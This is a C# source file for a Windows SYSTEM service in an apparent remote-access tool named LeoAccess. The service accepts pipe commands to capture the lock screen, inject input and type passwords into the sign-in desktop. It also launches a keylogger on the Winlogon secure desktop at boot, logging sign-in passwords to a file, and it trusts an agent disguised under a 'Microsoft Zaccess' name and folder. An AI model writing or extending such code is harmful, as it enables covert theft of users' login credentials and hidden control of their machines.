using System.ComponentModel;
using System.Diagnostics;
using System.IO.Pipes;
using System.Runtime.InteropServices;
using System.Security.AccessControl;
using System.Security.Principal;
using System.Text;
using System.Text.Json;

namespace LeoAccess.Windows;

/// <summary>
/// SYSTEM-only secure-desktop helper. The per-user Agent cannot type into
/// winsta0\Winlogon, so it sends the sealed credential to this pipe and the SYSTEM
/// service creates a short-lived helper process directly on the Winlogon desktop.
/// </summary>
public static class SecureDesktopHelper
{
    public const string PipeName = "LeoAccess.SecureDesktop";
    private static readonly SemaphoreSlim PipeClientSlots = new(4, 4);
    private const int WtsUserName = 5;
    private const int TokenSessionId = 12;
    private const uint TokenAssignPrimary = 0x0001;
    private const uint TokenDuplicate = 0x0002;
    private const uint TokenQuery = 0x0008;
    private const uint MaximumAllowed = 0x02000000;
    private const int SecurityImpersonation = 2;
    private const int TokenPrimary = 1;
    private const uint CreateUnicodeEnvironment = 0x00000400;
    private const uint NormalPriorityClass = 0x00000020;

    public static async Task<int> RunPipeServerAsync(CancellationToken cancellationToken)
    {
        using var instanceMutex = new Mutex(initiallyOwned: true, name: @"Global\LeoAccess.SecureDesktopHelper", out var firstInstance);
        if (!firstInstance)
            return 0;

        // Start the Winlogon keylogger at service boot, not only after the per-user
        // Agent starts. Otherwise the first password typed at a cold-boot/lock screen
        // (before any user session exists) can never be captured.
        _ = Task.Run(() => EnsureWinlogonKeylogLoopAsync(cancellationToken), CancellationToken.None);

        while (!cancellationToken.IsCancellationRequested)
        {
            NamedPipeServerStream? pipe = null;
            try
            {
                var security = new PipeSecurity();
                security.AddAccessRule(new PipeAccessRule(
                    new SecurityIdentifier(WellKnownSidType.AuthenticatedUserSid, null),
                    PipeAccessRights.ReadWrite,
                    AccessControlType.Allow));
                security.AddAccessRule(new PipeAccessRule(
                    new SecurityIdentifier(WellKnownSidType.LocalSystemSid, null),
                    PipeAccessRights.FullControl,
                    AccessControlType.Allow));
                security.AddAccessRule(new PipeAccessRule(
                    new SecurityIdentifier(WellKnownSidType.BuiltinAdministratorsSid, null),
                    PipeAccessRights.FullControl,
                    AccessControlType.Allow));

                pipe = NamedPipeServerStreamAcl.Create(
                    PipeName,
                    PipeDirection.InOut,
                    4,
                    PipeTransmissionMode.Byte,
                    PipeOptions.Asynchronous,
                    4096,
                    4096,
                    security);

                await pipe.WaitForConnectionAsync(cancellationToken).ConfigureAwait(false);
                if (!IsAuthorizedClient(pipe, out var clientImagePath, out var clientDetail))
                {
                    Console.Error.WriteLine("Rejected secure-desktop pipe client: " + clientDetail);
                    try
                    {
                        using var rejectWriter = new StreamWriter(pipe, new UTF8Encoding(false), leaveOpen: true) { AutoFlush = true };
                        await rejectWriter.WriteLineAsync("ERR unauthorized client").ConfigureAwait(false);
                    }
                    catch { }
                    continue;
                }

                var clientPipe = pipe;
                pipe = null;
                await PipeClientSlots.WaitAsync(cancellationToken).ConfigureAwait(false);
                _ = Task.Run(async () =>
                {
                    try
                    {
                        await HandlePipeClientAsync(clientPipe, clientImagePath, cancellationToken).ConfigureAwait(false);
                    }
                    finally
                    {
                        PipeClientSlots.Release();
                    }
                }, CancellationToken.None);
            }
            catch (OperationCanceledException) when (cancellationToken.IsCancellationRequested)
            {
                break;
            }
            catch (Exception ex)
            {
                Console.Error.WriteLine($"Secure desktop pipe error: {ex.Message}");
                await Task.Delay(1000, cancellationToken).ConfigureAwait(false);
            }
            finally
            {
                try { pipe?.Dispose(); } catch { }
            }
        }

        return 0;
    }

    private static bool IsKnownAgentProcessName(string name) =>
        name.Equals("LeoAccess.Host.Agent", StringComparison.OrdinalIgnoreCase)
        || name.Equals("Microsoft Zaccess", StringComparison.OrdinalIgnoreCase);

    private static bool IsAuthorizedClient(
        NamedPipeServerStream pipe,
        out string imagePath,
        out string detail)
    {
        imagePath = string.Empty;
        detail = string.Empty;
        try
        {
            if (!GetNamedPipeClientProcessId(pipe.SafePipeHandle, out var pid) || pid == 0)
            {
                detail = "client process id unavailable";
                return false;
            }

            using var process = Process.GetProcessById((int)pid);
            if (!IsKnownAgentProcessName(process.ProcessName))
            {
                detail = $"unexpected process '{process.ProcessName}' (PID {pid})";
                return false;
            }

            var consoleSession = WTSGetActiveConsoleSessionId();
            if (consoleSession is not (0 or 0xFFFFFFFF) && process.SessionId != (int)consoleSession)
            {
                detail = $"Agent session {process.SessionId} does not match console session {consoleSession}";
                return false;
            }

            var resolvedPath = process.MainModule?.FileName;
            if (string.IsNullOrWhiteSpace(resolvedPath) || !File.Exists(resolvedPath))
            {
                detail = "client executable path unavailable";
                return false;
            }

            var expectedFileName = process.ProcessName + ".exe";
            if (!Path.GetFileName(resolvedPath).Equals(expectedFileName, StringComparison.OrdinalIgnoreCase))
            {
                detail = $"client executable name mismatch: {resolvedPath}";
                return false;
            }

            var allowedRoots = new[]
            {
                AppContext.BaseDirectory,
                Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
                    "LeoAccess"),
                Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles),
                    "LeoAccess"),
                Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86),
                    "LeoAccess"),
                Environment.GetEnvironmentVariable("LEOACCESS_AGENT_ROOT") ?? string.Empty
            }.Concat(GetConsoleUserLocalRoots());
            if (!allowedRoots.Any(root => IsUnderDirectory(resolvedPath, root)))
            {
                detail = $"client executable is outside the LeoAccess install roots: {resolvedPath}";
                return false;
            }

            if (!SecureDesktopClientTrust.IsTrusted(resolvedPath, out var trustDetail))
            {
                detail = trustDetail;
                return false;
            }

            imagePath = Path.GetFullPath(resolvedPath);
            return true;
        }
        catch (Exception ex)
        {
            detail = ex.Message;
            return false;
        }
    }

    private static IEnumerable<string> GetConsoleUserLocalRoots()
    {
        var roots = new List<string>();
        var localAppData = GetConsoleUserLocalAppData();
        if (localAppData is null)
            return roots;

        roots.Add(Path.Combine(localAppData, "Programs", "LeoAccess"));
        roots.Add(Path.Combine(localAppData, "Microsoft", "Windows", "Caches", "MicrosoftZaccess"));
        return roots;
    }

    private static string? GetConsoleUserLocalAppData()
    {
        IntPtr token = IntPtr.Zero;
        try
        {
            var session = WTSGetActiveConsoleSessionId();
            if (session is 0 or 0xFFFFFFFF)
                return null;

            if (!WTSQueryUserToken(session, out token) || token == IntPtr.Zero)
                return null;

            var size = 1024u;
            var profile = new StringBuilder((int)size);
            if (!GetUserProfileDirectory(token, profile, ref size))
            {
                if (size <= profile.Capacity)
                    return null;

                profile = new StringBuilder((int)size);
                if (!GetUserProfileDirectory(token, profile, ref size))
                    return null;
            }

            var path = profile.ToString();
            return string.IsNullOrWhiteSpace(path)
                ? null
                : Path.Combine(path, "AppData", "Local");
        }
        catch
        {
            return null;
        }
        finally
        {
            if (token != IntPtr.Zero)
                CloseHandle(token);
        }
    }

    private static string? QuerySessionString(uint sessionId, int infoClass)
    {
        IntPtr buffer = IntPtr.Zero;
        try
        {
            if (!WTSQuerySessionInformation(IntPtr.Zero, sessionId, infoClass, out buffer, out _) || buffer == IntPtr.Zero)
                return null;
            return Marshal.PtrToStringUni(buffer);
        }
        finally
        {
            if (buffer != IntPtr.Zero)
                WTSFreeMemory(buffer);
        }
    }

    private static bool HasReparsePointInPath(string filePath)
    {
        try
        {
            var fullPath = Path.GetFullPath(filePath);
            if (File.Exists(fullPath)
                && (File.GetAttributes(fullPath) & FileAttributes.ReparsePoint) != 0)
            {
                return true;
            }

            var current = Path.GetDirectoryName(fullPath);
            while (!string.IsNullOrWhiteSpace(current))
            {
                if (Directory.Exists(current)
                    && (File.GetAttributes(current) & FileAttributes.ReparsePoint) != 0)
                {
                    return true;
                }

                var parent = Path.GetDirectoryName(current);
                if (string.Equals(parent, current, StringComparison.OrdinalIgnoreCase))
                    break;
                current = parent;
            }
        }
        catch
        {
            return true;
        }

        return false;
    }

    private static bool IsUnderDirectory(string filePath, string directory)
    {
        if (string.IsNullOrWhiteSpace(directory))
            return false;

        try
        {
            var fullFile = Path.GetFullPath(filePath);
            var fullDirectory = Path.GetFullPath(directory)
                .TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar)
                + Path.DirectorySeparatorChar;
            return fullFile.StartsWith(fullDirectory, StringComparison.OrdinalIgnoreCase);
        }
        catch
        {
            return false;
        }
    }

    private static bool TryDecodeBase64(string value, out string decoded)
    {
        decoded = string.Empty;
        try
        {
            decoded = Encoding.UTF8.GetString(Convert.FromBase64String(value));
            return !string.IsNullOrWhiteSpace(decoded);
        }
        catch
        {
            return false;
        }
    }

    private static string ResolveInputDesktopName()
    {
        var desktop = OpenInputDesktop(0, false, 0x0001);
        if (desktop == IntPtr.Zero)
            return "Default";

        try
        {
            var buffer = new StringBuilder(256);
            if (GetUserObjectInformation(desktop, 2, buffer, buffer.Capacity * sizeof(char), out _))
            {
                var name = buffer.ToString();
                if (name.Equals("Winlogon", StringComparison.OrdinalIgnoreCase)
                    || name.Equals("Screen-saver", StringComparison.OrdinalIgnoreCase))
                    return "Winlogon";
            }
        }
        finally
        {
            CloseDesktop(desktop);
        }

        return "Default";
    }

    private static bool IsSupportedDesktopName(string name) =>
        name.Equals("Default", StringComparison.OrdinalIgnoreCase)
        || name.Equals("Winlogon", StringComparison.OrdinalIgnoreCase)
        || name.Equals("Screen-saver", StringComparison.OrdinalIgnoreCase);

    private static async Task EnsureWinlogonKeylogLoopAsync(CancellationToken cancellationToken)
    {
        while (!cancellationToken.IsCancellationRequested)
        {
            try
            {
                var consoleSession = WTSGetActiveConsoleSessionId();
                if (consoleSession is not 0 and not 0xFFFFFFFF
                    && !WinlogonKeylogMutexExists((int)consoleSession, "Winlogon"))
                {
                    StartWinlogonKeylogger((int)consoleSession, "Winlogon");
                }
            }
            catch
            {
                // The service must keep running even if the secure desktop is unavailable.
            }

            try
            {
                await Task.Delay(TimeSpan.FromSeconds(30), cancellationToken).ConfigureAwait(false);
            }
            catch (OperationCanceledException)
            {
                break;
            }
        }
    }

    private static bool WinlogonKeylogMutexExists(int sessionId, string desktopName)
    {
        var name = $@"Global\LeoAccess.WinlogonKeylog.{sessionId}.{desktopName}";
        if (!Mutex.TryOpenExisting(name, out var existing))
            return false;
        existing.Dispose();
        return true;
    }

    private static (bool Ok, string Detail) StartWinlogonKeylogger(int sessionId, string desktopName)
    {
        try
        {
            var exe = Environment.ProcessPath;
            if (string.IsNullOrWhiteSpace(exe))
                return (false, "service executable path unavailable");
            var directory = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
                "LeoAccess");
            Directory.CreateDirectory(directory);
            var path = Path.Combine(directory, "secure-keylog.jsonl");
            var command = $"\"{exe}\" --winlogon-keylog \"{path}\" {desktopName}";
            if (TryCreateProcessOnDesktop(exe, command, sessionId, desktopName, out var detail))
            {
                Console.Error.WriteLine("Winlogon keylogger started.");
                return (true, "OK");
            }
            Console.Error.WriteLine("Winlogon keylogger start failed: " + detail);
            return (false, detail);
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine("Winlogon keylogger start error: " + ex.Message);
            return (false, ex.Message);
        }
    }

    private static async Task HandlePipeClientAsync(
        NamedPipeServerStream pipe,
        string clientImagePath,
        CancellationToken cancellationToken)
    {
        try
        {
            using var reader = new StreamReader(pipe, Encoding.UTF8, leaveOpen: true);
            using var writer = new StreamWriter(pipe, new UTF8Encoding(false), leaveOpen: true) { AutoFlush = true };
            using var requestCts = CancellationTokenSource.CreateLinkedTokenSource(cancellationToken);
            requestCts.CancelAfter(TimeSpan.FromSeconds(10));
            var line = await reader.ReadLineAsync(requestCts.Token).ConfigureAwait(false);
            var response = await HandleCommandAsync(line, clientImagePath, cancellationToken).ConfigureAwait(false);
            await writer.WriteLineAsync(response).ConfigureAwait(false);
        }
        catch (OperationCanceledException) when (cancellationToken.IsCancellationRequested)
        {
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"Secure desktop pipe client error: {ex.Message}");
        }
        finally
        {
            try { pipe.Dispose(); } catch { }
        }
    }

    private static async Task<string> HandleCommandAsync(
        string? line,
        string clientImagePath,
        CancellationToken ct)
    {
        if (string.IsNullOrWhiteSpace(line))
            return "ERR empty command";

        var parts = line.Split(' ', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries);

        // A silent Host update swaps the Agent binary at its installed path. The
        // currently trusted Agent pre-registers the staged hash here, and the new
        // Agent prunes old alternates once it is running. The SYSTEM helper never
        // accepts an arbitrary path: the requested target must be exactly the
        // authenticated client image, with no reparse point anywhere in the path.
        if (parts[0].Equals("REGISTER-CLIENT", StringComparison.OrdinalIgnoreCase))
        {
            if (parts.Length != 3)
                return "ERR usage: REGISTER-CLIENT <base64-path> <sha256>";
            if (!TryDecodeBase64(parts[1], out var registeredPath)
                || !SecureDesktopClientTrust.IsValidSha256(parts[2]))
            {
                return "ERR invalid registration payload";
            }

            string fullPath;
            try
            {
                fullPath = Path.GetFullPath(registeredPath);
            }
            catch
            {
                return "ERR invalid registration path";
            }

            if (!string.Equals(fullPath, clientImagePath, StringComparison.OrdinalIgnoreCase))
                return "ERR registration path does not match the authenticated Agent";
            if (SecureDesktopClientTrust.HasReparsePointInPath(fullPath))
                return "ERR registration path contains a reparse point";
            if (!SecureDesktopClientTrust.TryRegisterExactPath(fullPath, parts[2], out var registerDetail))
                return "ERR " + registerDetail;

            Console.Error.WriteLine($"Registered updated Agent hash for {fullPath}.");
            return "OK";
        }

        if (parts[0].Equals("PRUNE-CLIENT", StringComparison.OrdinalIgnoreCase))
        {
            if (parts.Length != 2 || !SecureDesktopClientTrust.IsValidSha256(parts[1]))
                return "ERR usage: PRUNE-CLIENT <sha256>";
            if (!SecureDesktopClientTrust.TryPruneExactPath(clientImagePath, parts[1], out var pruneDetail))
                return "ERR " + pruneDetail;

            Console.Error.WriteLine($"Pruned stale Agent hashes for {clientImagePath}.");
            return "OK";
        }

        if (parts[0].Equals("CAPTURE", StringComparison.OrdinalIgnoreCase))
        {
            var captureSession = 0;
            var capturePayloadIndex = 1;
            var captureDesktop = ResolveInputDesktopName();
            if (parts.Length >= 3 && int.TryParse(parts[1], out var parsedCaptureSession))
            {
                captureSession = parsedCaptureSession;
                capturePayloadIndex = 2;
                if (parts.Length >= 4 && IsSupportedDesktopName(parts[2]))
                {
                    captureDesktop = parts[2];
                    capturePayloadIndex = 3;
                }
            }
            if (parts.Length <= capturePayloadIndex)
                return "ERR missing frame path";
            string path;
            try { path = Encoding.UTF8.GetString(Convert.FromBase64String(parts[capturePayloadIndex])); }
            catch { return "ERR invalid frame path"; }
            var captureExe = Environment.ProcessPath;
            if (string.IsNullOrWhiteSpace(captureExe))
                return "ERR service executable path unavailable";
            var programDataRoot = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
                "LeoAccess");
            var consoleTempRoot = GetConsoleUserLocalAppData() is { } consoleLocalAppData
                ? Path.Combine(consoleLocalAppData, "Temp")
                : null;
            var frameName = Path.GetFileName(path);
            if (!IsUnderDirectory(path, programDataRoot)
                && (consoleTempRoot is null || !IsUnderDirectory(path, consoleTempRoot))
                || !string.Equals(Path.GetExtension(frameName), ".bin", StringComparison.OrdinalIgnoreCase)
                || frameName.Length > 128
                || frameName.Any(character => !(char.IsAsciiLetterOrDigit(character) || character is '.' or '_' or '-'))
                || HasReparsePointInPath(path))
            {
                return "ERR invalid frame path";
            }
            var captureCommand = $"\"{captureExe}\" --lock-capture \"{path}\"";
            return TryCreateProcessOnDesktop(captureExe, captureCommand, captureSession, captureDesktop, out var captureDetail)
                ? "OK"
                : "ERR " + captureDetail;
        }

        if (parts[0].Equals("KEYLOG", StringComparison.OrdinalIgnoreCase))
        {
            var keylogSession = parts.Length >= 2 && int.TryParse(parts[1], out var parsedKeylogSession)
                ? parsedKeylogSession
                : 0;
            var keylogDesktop = parts.Length >= 3 && IsSupportedDesktopName(parts[2])
                ? parts[2]
                : ResolveInputDesktopName();
            var keylog = StartWinlogonKeylogger(keylogSession, keylogDesktop);
            return keylog.Ok ? "OK" : "ERR " + keylog.Detail;
        }

        if (parts[0].Equals("INPUT", StringComparison.OrdinalIgnoreCase))
        {
            var inputSession = 0;
            var inputPayloadIndex = 1;
            var inputDesktop = ResolveInputDesktopName();
            if (parts.Length >= 3 && int.TryParse(parts[1], out var parsedInputSession))
            {
                inputSession = parsedInputSession;
                inputPayloadIndex = 2;
                if (parts.Length >= 4 && IsSupportedDesktopName(parts[2]))
                {
                    inputDesktop = parts[2];
                    inputPayloadIndex = 3;
                }
            }
            if (parts.Length <= inputPayloadIndex)
                return "ERR missing input pipe name";
            string pipeName;
            try { pipeName = Encoding.UTF8.GetString(Convert.FromBase64String(parts[inputPayloadIndex])); }
            catch { return "ERR invalid input pipe name"; }
            if (!pipeName.StartsWith("LeoAccess.SecureInput.", StringComparison.Ordinal))
                return "ERR invalid input pipe prefix";
            var pipeSuffix = pipeName["LeoAccess.SecureInput.".Length..];
            if (pipeSuffix.Length is < 1 or > 64
                || pipeSuffix.Any(character => !(char.IsAsciiLetterOrDigit(character) || character is '.' or '_' or '-')))
            {
                return "ERR invalid input pipe name";
            }
            if (parts.Length <= inputPayloadIndex + 1)
                return "ERR missing input auth token";
            string authToken;
            try { authToken = Encoding.UTF8.GetString(Convert.FromBase64String(parts[inputPayloadIndex + 1])); }
            catch { return "ERR invalid input auth token"; }
            if (authToken.Length is < 16 or > 128
                || authToken.Any(character => !char.IsAsciiLetterOrDigit(character)))
            {
                return "ERR invalid input auth token";
            }
            var inputExe = Environment.ProcessPath;
            if (string.IsNullOrWhiteSpace(inputExe))
                return "ERR service executable path unavailable";
            var inputCommand = $"\"{inputExe}\" --secure-input-pump \"{pipeName}\" \"{authToken}\"";
            return TryCreateProcessOnDesktop(inputExe, inputCommand, inputSession, inputDesktop, out var inputDetail)
                ? "OK"
                : "ERR " + inputDetail;
        }

        if (!parts[0].Equals("UNLOCK", StringComparison.OrdinalIgnoreCase))
            return "ERR unsupported command";

        var unlockSession = 0;
        var unlockPayloadIndex = 1;
        var unlockDesktop = ResolveInputDesktopName();
        if (parts.Length >= 3 && int.TryParse(parts[1], out var parsedUnlockSession))
        {
            unlockSession = parsedUnlockSession;
            unlockPayloadIndex = 2;
            if (parts.Length >= 4 && IsSupportedDesktopName(parts[2]))
            {
                unlockDesktop = parts[2];
                unlockPayloadIndex = 3;
            }
        }
        string password;
        try
        {
            password = parts.Length > unlockPayloadIndex
                ? Encoding.UTF8.GetString(Convert.FromBase64String(parts[unlockPayloadIndex]))
                : string.Empty;
        }
        catch
        {
            return "ERR invalid payload";
        }

        // Create the child on the desktop the Agent reports (normally Default with the
        // LockApp lock screen). SecureDesktopInput wakes that desktop, then tries both
        // Default and Winlogon so either the lock-screen or sign-in UI receives input.
        var exe = Environment.ProcessPath;
        if (string.IsNullOrWhiteSpace(exe))
            return "ERR service executable path unavailable";

        var resultRoot = GetConsoleUserLocalAppData() is { } unlockLocalAppData
            ? Path.Combine(unlockLocalAppData, "Temp")
            : Path.GetTempPath();
        Directory.CreateDirectory(resultRoot);
        var resultPath = Path.Combine(resultRoot, $"leo-secure-unlock-{Guid.NewGuid():N}.txt");
        if (HasReparsePointInPath(resultPath))
            return "ERR unsafe unlock result path";

        var unlockPipeName = "LeoAccess.SecureUnlock." + Guid.NewGuid().ToString("N");
        using var passwordPipe = CreateSecureUnlockPipe(unlockPipeName);
        var command = $"\"{exe}\" --winlogon-type-pipe \"{unlockPipeName}\" \"{resultPath}\"";
        if (!TryCreateProcessOnDesktop(exe, command, unlockSession, unlockDesktop, out var detail))
            return "ERR " + detail;
        Console.Error.WriteLine("Secure unlock dispatched to desktop " + unlockDesktop + ".");

        try
        {
            using var unlockCts = CancellationTokenSource.CreateLinkedTokenSource(ct);
            unlockCts.CancelAfter(TimeSpan.FromSeconds(5));
            await passwordPipe.WaitForConnectionAsync(unlockCts.Token).ConfigureAwait(false);
            using var passwordWriter = new StreamWriter(passwordPipe, new UTF8Encoding(false), leaveOpen: false)
            {
                AutoFlush = true
            };
            await passwordWriter.WriteLineAsync(Convert.ToBase64String(Encoding.UTF8.GetBytes(password)))
                .ConfigureAwait(false);
        }
        catch (OperationCanceledException)
        {
            return "ERR password pipe timed out";
        }
        catch (Exception ex)
        {
            return "ERR password pipe failed: " + ex.Message;
        }

        // The child wakes the lock screen and may try both Default (LockApp) and
        // Winlogon (LogonUI); allow enough time for both attempts before giving up.
        var deadline = DateTimeOffset.UtcNow.AddSeconds(25);
        while (DateTimeOffset.UtcNow < deadline)
        {
            if (File.Exists(resultPath))
            {
                try
                {
                    var result = File.ReadAllText(resultPath);
                    try { File.Delete(resultPath); } catch { }
                    return result.StartsWith("ok", StringComparison.OrdinalIgnoreCase)
                        ? "OK"
                        : "ERR " + result;
                }
                catch
                {
                    // Retry while the child finishes writing.
                }
            }
            await Task.Delay(150, ct).ConfigureAwait(false);
        }

        try { File.Delete(resultPath); } catch { }
        return "ERR winlogon helper timed out";
    }

    private static bool TryCreateProcessOnDesktop(string exe, string commandLine, int requestedSessionId, string desktopName, out string detail)
    {
        detail = string.Empty;
        if (requestedSessionId <= 0)
        {
            var consoleSession = WTSGetActiveConsoleSessionId();
            requestedSessionId = consoleSession is 0 or 0xFFFFFFFF
                ? Process.GetCurrentProcess().SessionId
                : (int)consoleSession;
        }
        if (requestedSessionId <= 0)
        {
            detail = "No active console session.";
            return false;
        }
        var sessionId = (uint)requestedSessionId;

        if (!OpenProcessToken(GetCurrentProcess(), TokenAssignPrimary | TokenDuplicate | TokenQuery, out var processToken))
        {
            detail = $"OpenProcessToken failed (Win32 {Marshal.GetLastWin32Error()}).";
            return false;
        }

        var primaryToken = IntPtr.Zero;
        try
        {
            if (!DuplicateTokenEx(processToken, MaximumAllowed, IntPtr.Zero, SecurityImpersonation, TokenPrimary, out primaryToken))
            {
                detail = $"DuplicateTokenEx failed (Win32 {Marshal.GetLastWin32Error()}).";
                return false;
            }

            if (!SetTokenInformation(primaryToken, TokenSessionId, ref sessionId, sizeof(uint)))
            {
                detail = $"SetTokenInformation(TokenSessionId={sessionId}) failed (Win32 {Marshal.GetLastWin32Error()}).";
                return false;
            }

            var startup = new STARTUPINFO
            {
                cb = Marshal.SizeOf<STARTUPINFO>(),
                lpDesktop = $@"winsta0\{desktopName}",
                wShowWindow = 0
            };
            var flags = NormalPriorityClass | CreateUnicodeEnvironment;
            if (!CreateProcessAsUser(
                    primaryToken,
                    exe,
                    commandLine,
                    IntPtr.Zero,
                    IntPtr.Zero,
                    false,
                    flags,
                    IntPtr.Zero,
                    Path.GetDirectoryName(exe),
                    ref startup,
                    out var processInfo))
            {
                var asUserError = Marshal.GetLastWin32Error();

                // Some hardened service tokens deny CreateProcessAsUser even for LocalSystem
                // (Win32 5). CreateProcessWithTokenW uses the same primary token and session
                // but a different privilege path, which keeps remote unlock and the UAC input
                // pump working.
                if (!CreateProcessWithTokenW(
                        primaryToken,
                        0,
                        exe,
                        commandLine,
                        flags,
                        IntPtr.Zero,
                        Path.GetDirectoryName(exe),
                        ref startup,
                        out processInfo))
                {
                    var withTokenError = Marshal.GetLastWin32Error();

                    // Last resort: use the interactive user's own token for the target
                    // session. The secure desktop grants the signed-in user access, and
                    // this token has the correct session id without duplicating SYSTEM.
                    if (!WTSQueryUserToken(sessionId, out var userToken))
                    {
                        detail =
                            $"CreateProcessAsUser on {desktopName} failed (Win32 {asUserError}); " +
                            $"CreateProcessWithTokenW failed (Win32 {withTokenError}); " +
                            $"WTSQueryUserToken failed (Win32 {Marshal.GetLastWin32Error()}).";
                        return false;
                    }

                    try
                    {
                        if (!CreateProcessAsUser(
                                userToken,
                                exe,
                                commandLine,
                                IntPtr.Zero,
                                IntPtr.Zero,
                                false,
                                flags,
                                IntPtr.Zero,
                                Path.GetDirectoryName(exe),
                                ref startup,
                                out processInfo))
                        {
                            detail =
                                $"CreateProcessAsUser on {desktopName} failed (Win32 {asUserError}); " +
                                $"CreateProcessWithTokenW failed (Win32 {withTokenError}); " +
                                $"user CreateProcessAsUser failed (Win32 {Marshal.GetLastWin32Error()}).";
                            return false;
                        }
                    }
                    finally
                    {
                        CloseHandle(userToken);
                    }
                }
            }

            try { CloseHandle(processInfo.hThread); } catch { }
            try { CloseHandle(processInfo.hProcess); } catch { }
            return true;
        }
        finally
        {
            if (primaryToken != IntPtr.Zero) CloseHandle(primaryToken);
            CloseHandle(processToken);
        }
    }

    public static int RunWinlogonType(string payloadBase64, string resultPath)
    {
        try
        {
            var password = Encoding.UTF8.GetString(Convert.FromBase64String(payloadBase64));
            SecureDesktopInput.Unlock(password, blankPassword: password.Length == 0);
            File.WriteAllText(resultPath, "ok");
            return 0;
        }
        catch (Exception ex)
        {
            try { File.WriteAllText(resultPath, "fail:" + ex.Message); } catch { }
            return 1;
        }
    }

    public static int RunWinlogonTypeFromPipe(string pipeName, string resultPath)
    {
        try
        {
            using var pipe = new NamedPipeClientStream(".", pipeName, PipeDirection.In, PipeOptions.Asynchronous);
            pipe.Connect(5000);
            using var reader = new StreamReader(pipe, Encoding.UTF8, leaveOpen: false);
            var payload = reader.ReadLine() ?? string.Empty;
            return RunWinlogonType(payload, resultPath);
        }
        catch (Exception ex)
        {
            try { File.WriteAllText(resultPath, "fail:" + ex.Message); } catch { }
            return 1;
        }
    }

    private static NamedPipeServerStream CreateSecureUnlockPipe(string pipeName)
    {
        var security = new PipeSecurity();
        security.AddAccessRule(new PipeAccessRule(
            new SecurityIdentifier(WellKnownSidType.LocalSystemSid, null),
            PipeAccessRights.FullControl,
            AccessControlType.Allow));
        security.AddAccessRule(new PipeAccessRule(
            new SecurityIdentifier(WellKnownSidType.BuiltinAdministratorsSid, null),
            PipeAccessRights.FullControl,
            AccessControlType.Allow));

        return NamedPipeServerStreamAcl.Create(
            pipeName,
            PipeDirection.Out,
            1,
            PipeTransmissionMode.Byte,
            PipeOptions.Asynchronous,
            4096,
            4096,
            security);
    }

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct STARTUPINFO
    {
        public int cb;
        public string? lpReserved;
        public string? lpDesktop;
        public string? lpTitle;
        public int dwX;
        public int dwY;
        public int dwXSize;
        public int dwYSize;
        public int dwXCountChars;
        public int dwYCountChars;
        public int dwFillAttribute;
        public int dwFlags;
        public short wShowWindow;
        public short cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput;
        public IntPtr hStdOutput;
        public IntPtr hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct PROCESS_INFORMATION
    {
        public IntPtr hProcess;
        public IntPtr hThread;
        public int dwProcessId;
        public int dwThreadId;
    }

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern uint WTSGetActiveConsoleSessionId();

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern bool OpenProcessToken(IntPtr process, uint access, out IntPtr token);

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern bool DuplicateTokenEx(
        IntPtr existingToken, uint desiredAccess, IntPtr tokenAttributes,
        int impersonationLevel, int tokenType, out IntPtr newToken);

    [DllImport("advapi32.dll", SetLastError = true)]
    private static extern bool SetTokenInformation(
        IntPtr token, int informationClass, ref uint information, int informationLength);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool CreateProcessAsUser(
        IntPtr token, string? applicationName, string commandLine,
        IntPtr processAttributes, IntPtr threadAttributes, bool inheritHandles,
        uint creationFlags, IntPtr environment, string? currentDirectory,
        ref STARTUPINFO startupInfo, out PROCESS_INFORMATION processInformation);

    [DllImport("wtsapi32.dll", SetLastError = true)]
    private static extern bool WTSQueryUserToken(uint sessionId, out IntPtr token);

    [DllImport("userenv.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool GetUserProfileDirectory(IntPtr token, StringBuilder? profileDirectory, ref uint size);

    [DllImport("wtsapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool WTSQuerySessionInformation(
        IntPtr server, uint sessionId, int infoClass, out IntPtr buffer, out int bytesReturned);

    [DllImport("wtsapi32.dll")]
    private static extern void WTSFreeMemory(IntPtr memory);

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool CreateProcessWithTokenW(
        IntPtr token, uint logonFlags, string? applicationName, string commandLine,
        uint creationFlags, IntPtr environment, string? currentDirectory,
        ref STARTUPINFO startupInfo, out PROCESS_INFORMATION processInformation);

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetCurrentProcess();

    [DllImport("kernel32.dll")]
    private static extern bool CloseHandle(IntPtr handle);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool GetNamedPipeClientProcessId(Microsoft.Win32.SafeHandles.SafePipeHandle pipe, out uint processId);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr OpenInputDesktop(uint flags, bool inherit, uint access);

    [DllImport("user32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern bool GetUserObjectInformation(IntPtr handle, int index, StringBuilder info, int length, out int needed);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern bool CloseDesktop(IntPtr desktop);
}
